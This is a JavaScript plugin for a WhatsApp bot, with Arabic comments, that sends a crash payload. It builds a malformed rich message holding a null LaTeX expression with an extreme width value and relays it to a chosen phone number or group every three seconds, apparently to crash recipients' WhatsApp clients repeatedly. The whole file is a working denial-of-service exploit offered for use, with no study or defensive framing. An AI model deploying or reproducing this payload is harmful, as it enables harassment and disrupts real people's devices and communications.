/*
 * Zenitsu — Oracle
 * كرش LaTeX (bitmap) — منقول من بلوجنات LINUX-BOT.
 */
import __req0 from '../utils/legacy.js';
const { adapt } = __req0;

if (!global.bitmapLoops) global.bitmapLoops = new Map();

if (!global.__bitmapSigint) {
  global.__bitmapSigint = true;
  process.on('SIGINT', () => {
    if (global.bitmapLoops) {
      for (const [, interval] of global.bitmapLoops) clearInterval(interval);
      global.bitmapLoops.clear();
    }
    process.exit(0);
  });
}

const KRECH = {
  botForwardedMessage: {
    message: {
      richResponseMessage: {
        messageType: 1,
        submessages: [
          {
            messageType: 8,
            latexMetadata: {
              text: '\0',
              expressions: [{ latexExpression: '\0', width: 99999999 }]
            }
          }
        ],
        contextInfo: { isForwarded: true, forwardOrigin: 4 }
      }
    }
  }
};

const fn = async (m, { conn, text, isOwner }) => {
  if (!isOwner && !m.fromMe) return m.reply('❌ *هذا الأمر للمطور فقط*');

  const firstArg = String(text || '').trim().split(/\s+/)[0];

  if (firstArg === 'ايقاف' || firstArg === 'stop' || firstArg === 'وقف') {
    if (global.bitmapLoops.has(m.chat)) {
      clearInterval(global.bitmapLoops.get(m.chat));
      global.bitmapLoops.delete(m.chat);
      await conn.sendMessage(m.chat, { react: { text: '🛑', key: m.key } });
      return m.reply('🛑 *تم إيقاف الكرش*');
    }
    return m.reply('❌ *مفيش كرش شغال في الجروب ده*');
  }

  if (firstArg === 'ايقاف_الكل' || firstArg === 'stopall') {
    for (const [, interval] of global.bitmapLoops) clearInterval(interval);
    global.bitmapLoops.clear();
    await conn.sendMessage(m.chat, { react: { text: '🛑', key: m.key } });
    return m.reply('🛑 *تم إيقاف كل الكرشات*');
  }

  if (global.bitmapLoops.has(m.chat)) {
    return m.reply('ℹ️ *في كرش شغال أصلاً. أوقفه بـ:*\n.كرش ايقاف');
  }

  const targetNumber = firstArg ? firstArg.replace(/[^0-9]/g, '') : '';
  const relay = async (jid) => {
    try {
      await conn.relayMessage(jid, KRECH);
    } catch {}
  };

  if (targetNumber && targetNumber.length >= 10) {
    const targetJid = targetNumber + '@s.whatsapp.net';
    await conn.sendMessage(m.chat, { react: { text: '⏳', key: m.key } });
    await m.reply(`🎯 *كرش مستمر*\n📱 ${targetNumber}\n⏱️ كل 3 ثواني\n🛑 للإيقاف: .كرش ايقاف`);
    await relay(targetJid);
    const interval = setInterval(() => relay(targetJid), 3000);
    global.bitmapLoops.set(m.chat, interval);
    await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });
    return;
  }

  await conn.sendMessage(m.chat, { react: { text: '⏳', key: m.key } });
  await relay(m.chat);
  const interval = setInterval(() => relay(m.chat), 3000);
  global.bitmapLoops.set(m.chat, interval);

  await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });
  return m.reply('✅ *بدأ الكرش المستمر*\n\n⏱️ كل 3 ثواني\n♾️ للإيقاف:\n.كرش ايقاف');
};

fn.command = /^(bitmap|كرش|latex)$/i;
fn.tags = ['tools'];
fn.rowner = true;

export default adapt(fn, {
  command: 'كرش',
  category: 'owner',
  description: 'كرش LaTeX (للمالك فقط)'
});
